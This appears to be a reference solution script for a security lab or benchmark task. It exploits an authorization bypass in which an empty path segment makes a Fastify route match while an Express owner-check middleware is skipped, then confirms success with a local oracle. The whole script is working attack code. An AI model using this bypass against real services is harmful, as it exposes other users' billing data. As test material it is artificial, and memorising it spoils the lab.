#!/bin/bash
# Reference exploit for the Ridgeline lab (CVE-2026-135279).
#
# Attacks only through port 8080:
#   1. log in as jordan to get a bearer session token
#   2. GET /api/workspaces//billing/statement (empty segment) so the request
#      matches the Fastify route /api/workspaces/:workspace/billing/statement
#      while the Express requireOwner middleware mounted on
#      /workspaces/:workspace/billing is skipped -- the statement of jordan's
#      home workspace (northbeam) is returned without an owner check
#   3. check the oracle on port 9090; exit 0 only if it reports solved
set -euo pipefail

BASE="http://127.0.0.1:8080"
ORACLE="http://127.0.0.1:9090/oracle"

for i in $(seq 1 30); do
  if curl -fsS "$BASE/healthz" >/dev/null 2>&1; then
    break
  fi
  sleep 1
done
curl -fsS "$BASE/healthz" >/dev/null || { echo "app not reachable on $BASE" >&2; exit 1; }

TOKEN=$(curl -sS -X POST "$BASE/api/login" \
  -H 'Content-Type: application/json' \
  -d '{"username":"jordan","password":"ridgeline-member-2026"}' \
  | sed -n 's/.*"token":"\([^"]*\)".*/\1/p')
[ -n "$TOKEN" ] || { echo "login failed" >&2; exit 1; }

# The attack: empty path segment between the two slashes.
BODY=$(curl -sS -H "Authorization: Bearer $TOKEN" "$BASE/api/workspaces//billing/statement")
printf '%s\n' "$BODY" | grep -q 'northbeam' || { echo "statement not returned" >&2; exit 1; }

STATE=$(curl -sS "$ORACLE")
[ "$STATE" = '{"solved":true}' ] || { echo "oracle did not report solved: $STATE" >&2; exit 1; }

echo "solved"
